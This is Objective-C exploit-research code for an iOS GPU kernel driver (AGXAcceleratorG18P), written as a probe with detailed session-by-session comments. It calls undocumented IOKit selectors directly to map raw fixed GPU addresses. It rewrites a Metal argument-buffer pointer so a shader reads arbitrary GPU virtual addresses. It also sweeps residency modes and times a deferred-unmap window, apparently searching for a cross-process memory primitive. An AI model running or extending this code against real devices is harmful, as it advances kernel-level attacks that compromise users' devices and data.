// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// RESIDENT_RACE — Session 20.
//
// First-principles decision (no user choice needed): occupancy is a MEANS,
// the cross-owner race is the GOAL. Two known contaminants must be removed
// before any negative result can be trusted:
//
//   (1) RESIDENCY EVICTION (learned from public work, and CONFIRMED absent from
//       our own code): every probe so far never calls sel 11 at all, and the
//       raw-GVA compute reader bypasses Metal residency tracking. AGX's
//       background evictor unmaps idle fixed-GVA resources within seconds, so
//       GPU reads return 0 while CPU backing is intact. That masquerades as
//       "cross-owner access failed" => our PHYS_JUDGE hits=0/64 may be a FALSE
//       NEGATIVE. Fix: hold residency through a REAL Metal resource + real
//       Metal commits, and re-verify the baseline before every round.
//
//   (2) GPU FAULT CONTAMINATION: Metal AGXCL block replay faults every time
//       (Session 16 oracle, delta=1), destroying GMMU/TLB state. Fix: apply
//       pressure with the PROVEN-CLEAN bulk primitive from Session 19
//       (N queues x SignalEvent, 512/512 clean, zero restarts).
//
// Design: use ordinary Metal buffers (not raw fixed GVA) so residency is
// tracked by Metal itself. A victim buffer holds a canary. Many external
// connections apply clean queue pressure. Between rounds we run a real Metal
// compute pass that reads the victim buffer, and we ALWAYS first re-verify a
// control read of our own buffer. Only rounds with a verified-good baseline
// count. We report cross-owner hits AND baseline validity separately, so a
// zero-hit result can be distinguished from an evicted/invalid measurement.

static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// ARGBUF_GVA — Session 21. The bottleneck was mis-stated by us.
//
// FIRST-PRINCIPLES REFRAME (external evidence, not guesswork):
//   "clean"      = property of WHERE THE COMMAND STREAM COMES FROM
//   "reads mem"  = property of WHERE THE DATA POINTER COMES FROM
// These are ORTHOGONAL. We kept hunting for one command id satisfying both,
// which is the same carrier-vs-property error corrected in Session 19.
//
// External fine-grained sources pulled this round:
//  - Kurt-228/ios27-research docs/agx_queue_execution.md §8.6 (final verdict):
//    a hand-built raw sel-25 stream can NEVER execute. The packed device
//    command stream grammar lives ONLY in the AGXMetal userland encoders;
//    the kext's parseAndValidate checks bounds/counters, not semantics.
//    => decoding id=2/id=4 layouts further is a dead end. Stop.
//  - Kurt-228 docs/agx_blit_stream.md: even Metal's blit COPY is a CDM compute
//    dispatch running the built-in MSL kernel copy_buffer; src/dst GPUVAs ride
//    in a driver table. So "a GPU command that reads memory" IS a compute pass.
//  - kevinisgoated24-spec/KernelResearch metal_fuzz.swift: Metal argument
//    buffers ENCODE GPU RESOURCE HANDLES = raw 64-bit buffer GPU VAs. A shader
//    reading through the argument buffer makes the GPU dereference those VAs.
//  - rowanwang67 runtime_validation/UAT_DEKKER...: sel 8 with inb+32 (requested
//    GVA) and inb+40 (length) non-zero triggers IOGPUResource::mapAtAddressLength
//    fixed-address mapping; they then read those fixed GVAs with GPU COMPUTE.
//    Accepted fixed-GVA window on p_uc: [0x1600000000, 0x8000000000), high
//    alignment (4GB multiples pass). sel 11 mode 5 = make-resident.
//
// => THE ANSWER: generate the command stream with the LEGAL Metal encoder
//    (so it executes cleanly), and supply the address by rewriting the
//    argument buffer's .pointer slot to our raw GVA (so it reads OUR address).
//    Two orthogonal properties satisfied by two different means. No new
//    kernel command id needed, no entitlement, no KRW.
//
// This probe PROVES the mechanism in stages, each with a hard gate:
//   P0  argument-buffer pointer slot really is a raw GPU VA (sentinel scan)
//   P1  baseline: shader reads through argBuf -> must return our own canary
//   P2  rewrite the slot to a SECOND buffer's VA -> must return THAT canary
//       (proves the GPU dereferences the slot value, not a cached binding)
//   P3  fixed-GVA raw resource via sel 8 (inb+32/+40), then rewrite slot to it
//       -> real GPU read of a raw fixed GVA, clean, no block replay.
// Every stage checks recoveryCount delta and command-buffer status.

static id<MTLComputePipelineState> gArgPSO;

static int setupArgPSO(void) {
    // Shader dereferences the pointer INSIDE the argument buffer.
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "struct Args { device const uint* p; };\n"
                     "kernel void rd(device Args& a [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = a.p[gid];\n"
                     "}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[gDev newLibraryWithSource:src options:nil error:&err];
    if(!lib){ logline("argPSO lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    if(!fn) return -1;
    gArgPSO=[gDev newComputePipelineStateWithFunction:fn error:&err];
    if(!gArgPSO){ logline("argPSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Read N uints THROUGH the argument buffer into dst. Legal Metal submission.
static int argRead(id<MTLBuffer> argBuf, id<MTLBuffer> dst, NSUInteger n, int* outStatus){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
    [en setComputePipelineState:gArgPSO];
    [en setBuffer:argBuf offset:0 atIndex:0];
    [en setBuffer:dst offset:0 atIndex:1];
    // make both the argBuf and dst resident; the TARGET is reached only via the
    // encoded pointer, which is exactly the mechanism under test.
    [en useResource:argBuf usage:MTLResourceUsageRead];
    NSUInteger tg=MIN((NSUInteger)64,n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if(outStatus) *outStatus=(int)cb.status;
    return (cb.status==MTLCommandBufferStatusCompleted)?0:-1;
}


// GVA_REACH — Session 21 step 3. CORRECTION FIRST:
//
// xowner_arg reported foreignHits=184320, but the addresses prove those were
// NOT cross-owner: myGVA=0x1000001cd00 and the "external" GVAs ran
// 0x1000001d600..0x10000024900 — one contiguous arena, same process, same Metal
// device. Extra IOGPU connections in the SAME process do not create separate
// GPU address spaces. So that was ordinary intra-owner access. The probe's
// INTERPRET label was wrong and is corrected here. NOT a cross-owner primitive.
//
// What IS established: a clean (recDelta=0) arbitrary-GVA GPU read via the
// argument-buffer pointer slot. Now measure its REACH, which is the property
// that actually matters:
//   R1  arena-internal GVA           -> expect hit (control)
//   R2  arena-internal + large offset -> is there a bounds check?
//   R3  our own raw fixed GVA OUTSIDE the arena (0x2000000000, sel 8 exact)
//       with residency attempted several ways, since sel 11 mode 5 gave
//       0xe00002c2 on this build. Distinguish "unmapped/zero" from "denied".
//   R4  a GVA never allocated at all -> what does an invalid address do?
// Each result classified: hit / zero / other, plus cb status and recDelta.


// RESIDENT_FIX — Session 22. External fine-grained data + local disassembly
// overturned our "sel 11 is not the purgeable interface on G18P" verdict.
//
// EVIDENCE CHAIN (all from OUR OWN kernelcache, not guesswork):
//  - blacktop/symbolicator + Tims-Cooked iogpu.strings gave the real signature:
//      IOReturn IOGPUDevice::set_resource_purgeable(const uint32_t,
//              eIOGPUResourcePurgeable, eIOGPUResourcePurgeable*)
//    i.e. THREE args with an OUTPUT pointer. We had only ever passed 2 scalars
//    and NO structure output.
//  - Local entry 0xfffffe000a09ae98:
//      cbz w1  -> 0xe00002c2     (arg1 must be non-zero)
//      cbz x3  -> 0xe00002c2     (OUTPUT POINTER must be non-NULL)  <== our bug
//      sub w26,w2,#1; cmp w26,#5; b.hi -> reject   => mode in 1..6 (not 1..5!)
//  - Local userclient wrapper 0xfffffe000a07c520:
//      ldr w1,[x8]        <- scalarInput[0]  (rid)
//      ldr w8,[x8,#8]     <- scalarInput[1]  (mode)
//      ldr x3,[x2,#0x48]  <- structureOutput pointer
//    => the call REQUIRES a non-null structureOutput. Our 300-combination sweep
//       was invalid: it never satisfied this gate.
//  - mode dispatch inside the function: w23==5 and w23==6 take SPECIAL branches
//    (0xa077f64/0xa0780c0 and 0xa077528/0xa0a0c94); modes 1..3 go through
//    setPurgeable(mode,&out). So the external doc's "mode 5 = make-resident"
//    may not match G18P; we test all six and MEASURE with the GPU oracle.
//
// Method: for each mode, call with a proper 8-byte structureOutput, then use the
// Session 21 non-destructive GPU mapping oracle (argument-buffer GVA read) to
// see whether the raw fixed GVA became readable. Report kr, out value, and
// hit/zero/other separately. No blind conclusions.

static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"resident_fix.log"] UTF8String],"w");
    logline("RESIDENT_FIX begin — correct sel11 ABI (structureOutput REQUIRED, mode 1..6)\n");
    if(setupMetal()!=0||setupArgPSO()!=0){logline("setup fail\n");fclose(lf);_exit(1);}
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc){logline("no svc\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    const NSUInteger N=64; const size_t BYTES=N*sizeof(uint32_t);
    const uint32_t MINE=0xAAAA0000u, CAN=0xDDDD0000u;
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLBuffer> mine=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++) ((uint32_t*)mine.contents)[i]=MINE|i;
    id<MTLBuffer> argBuf=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,64);
    id<MTLArgumentEncoder> ae=[gDev newArgumentEncoderWithArguments:@[d]];
    [ae setArgumentBuffer:argBuf offset:0]; [ae setBuffer:mine offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int off=0; for(int q=0;q<8;q++){ if(*(uint64_t*)(ap+q*8)!=0x5555555555555555ULL){off=q*8;break;} }
    uint64_t myGVA=*(uint64_t*)(ap+off);

    // control gate
    memset(dst.contents,0,BYTES); int st=0;
    argRead(argBuf,dst,N,&st);
    uint32_t* dp=(uint32_t*)dst.contents;
    int h=0; for(NSUInteger i=0;i<N;i++) if(dp[i]==(MINE|i))h++;
    logline("GATE control hit=%d/%lu st=%d rec=%llu\n",h,(unsigned long)N,st,(unsigned long long)r0);
    if(h!=(int)N){logline("GATE FAIL\n");fclose(lf);_exit(2);}

    RawConn rc;
    if(openRaw(svc,&rc)!=0){logline("openRaw fail\n");fclose(lf);_exit(1);}
    uint8_t rIn[0x100]={0};
    const uint8_t bb[]={0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn,bb,sizeof(bb));
    uint64_t sz=0x40000;
    *(uint64_t*)(rIn+0x20)=0x2000000000ULL; *(uint64_t*)(rIn+0x28)=sz;
    *(uint64_t*)(rIn+0x38)=sz;*(uint64_t*)(rIn+0x40)=sz;*(uint64_t*)(rIn+0x48)=sz;
    uint8_t rOut[0x200]={0}; size_t os=0x200;
    kern_return_t kr8=IOConnectCallMethod(rc.c,8,NULL,0,rIn,0x100,NULL,NULL,rOut,&os);
    uint64_t gva=*(uint64_t*)rOut, cpu=*(uint64_t*)(rOut+8); uint32_t rid=*(uint32_t*)(rOut+0x24);
    logline("sel8 kr=%#x gva=%#llx cpu=%#llx rid=%u\n",kr8,
            (unsigned long long)gva,(unsigned long long)cpu,rid);
    if(!rid||!cpu){logline("resource fail\n");fclose(lf);_exit(1);}
    for(int i=0;i<(int)N;i++) ((uint32_t*)cpu)[i]=CAN|i;

    // baseline GPU read of the raw GVA (expect zero: not resident yet)
    *(uint64_t*)(ap+off)=gva;
    memset(dst.contents,0,BYTES); argRead(argBuf,dst,N,&st);
    int h0=0,z0=0,o0=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i]; if(v==(CAN|i))h0++; else if(v==0)z0++; else o0++;}
    logline("PRE  raw GVA read: hit=%d zero=%d other=%d st=%d\n",h0,z0,o0,st);

    // THE FIX: pass a real structureOutput. Sweep modes 1..6.
    int bestMode=-1,bestHit=0;
    for(uint64_t mode=1;mode<=6;mode++){
        uint64_t si[2]={rid,mode};
        uint8_t soS[0x20]={0}; size_t soSz=0x20;   // <-- non-null structureOutput
        double t0=nowUs();
        kern_return_t kr=IOConnectCallMethod(rc.c,11,si,2,NULL,0,NULL,NULL,soS,&soSz);
        double el=nowUs()-t0;
        uint32_t outv=*(uint32_t*)soS;
        logline("sel11{rid,%llu} +structOut: kr=%#x out=%u outSz=%zu lat=%.1fus%s\n",
                (unsigned long long)mode,kr,outv,soSz,el,(kr==KERN_SUCCESS)?"  <== ACCEPTED":"");
        if(kr!=KERN_SUCCESS) continue;
        // measure with the GPU oracle
        metalCopy(mine,dst,N);
        *(uint64_t*)(ap+off)=gva;
        memset(dst.contents,0,BYTES); argRead(argBuf,dst,N,&st);
        int hh=0,zz=0,oo=0;
        for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i]; if(v==(CAN|i))hh++; else if(v==0)zz++; else oo++;}
        logline("   after mode%llu: hit=%d zero=%d other=%d st=%d dst0=%08x\n",
                (unsigned long long)mode,hh,zz,oo,st,dp[0]);
        if(hh>bestHit){bestHit=hh;bestMode=(int)mode;}
        // restore control to confirm device health
        *(uint64_t*)(ap+off)=myGVA;
        memset(dst.contents,0,BYTES); argRead(argBuf,dst,N,&st);
        int ok=1; for(NSUInteger i=0;i<N;i++) if(dp[i]!=(MINE|i)){ok=0;break;}
        if(!ok){logline("   control broken after mode%llu — stop\n",(unsigned long long)mode);break;}
        usleep(5000);
    }
    logline("BEST mode=%d hit=%d/%lu\n",bestMode,bestHit,(unsigned long)N);
    if(bestHit==(int)N){
        logline("VERDICT: RESIDENCY ACHIEVED via sel11 mode%d with structureOutput.\n",bestMode);
        logline("         Session21's blocker is REMOVED. Window measurement now possible.\n");
        // immediately measure the deferred-unmap window
        uint64_t si9[1]={rid};
        double t9=nowUs();
        kern_return_t kr9=IOConnectCallMethod(rc.c,9,si9,1,NULL,0,NULL,NULL,NULL,NULL);
        logline("sel9 kr=%#x lat=%.1fus\n",kr9,nowUs()-t9);
        const int delays[]={0,1,10,100,500};
        int still=0;
        for(int i=0;i<5;i++){
            if(delays[i]) usleep(delays[i]*1000);
            metalCopy(mine,dst,N);
            *(uint64_t*)(ap+off)=gva;
            memset(dst.contents,0,BYTES); argRead(argBuf,dst,N,&st);
            int hh=0,zz=0,oo=0;
            for(NSUInteger k=0;k<(int)N;k++){uint32_t v=dp[k]; if(v==(CAN|k))hh++; else if(v==0)zz++; else oo++;}
            if(hh==(int)N) still++;
            logline("+%dms hit=%d zero=%d other=%d %s\n",delays[i],hh,zz,oo,
                    (hh==(int)N)?"STILL MAPPED":(zz==(int)N?"UNMAPPED":"partial"));
        }
        logline("deferred stillMapped=%d/5\n",still);
        uint8_t qIn[0x410]={0},qOut[16]={0}; size_t qs=16;
        double tc=nowUs();
        IOConnectCallMethod(rc.c,6,NULL,0,qIn,0x410,NULL,NULL,qOut,&qs);
        uint64_t qid=*(uint64_t*)qOut; uint64_t si7[1]={qid};
        if(qid) IOConnectCallMethod(rc.c,7,si7,1,NULL,0,NULL,NULL,NULL,NULL);
        double latC=nowUs()-tc;
        metalCopy(mine,dst,N);
        *(uint64_t*)(ap+off)=gva;
        memset(dst.contents,0,BYTES); argRead(argBuf,dst,N,&st);
        int hh=0,zz=0,oo=0;
        for(NSUInteger k=0;k<(int)N;k++){uint32_t v=dp[k]; if(v==(CAN|k))hh++; else if(v==0)zz++; else oo++;}
        logline("trigger sel6+7 lat=%.1fus -> hit=%d zero=%d other=%d %s\n",latC,hh,zz,oo,
                (zz==(int)N)?"COMMIT POINT LOCATED":"not committed");
    } else {
        logline("VERDICT: ABI accepted=%s but raw GVA still not GPU-readable (bestHit=%d).\n",
                (bestMode>=0)?"yes":"no",bestHit);
        logline("         If accepted-but-zero, the remaining gap is address-space/context,\n");
        logline("         not the sel11 ABI. Do NOT claim residency.\n");
    }
    uint64_t rz=readRecoveryCount();
    logline("FINAL recovery=%llu totalDelta=%lld\n",(unsigned long long)rz,(long long)(rz-r0));
    logline("RESIDENT_FIX done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
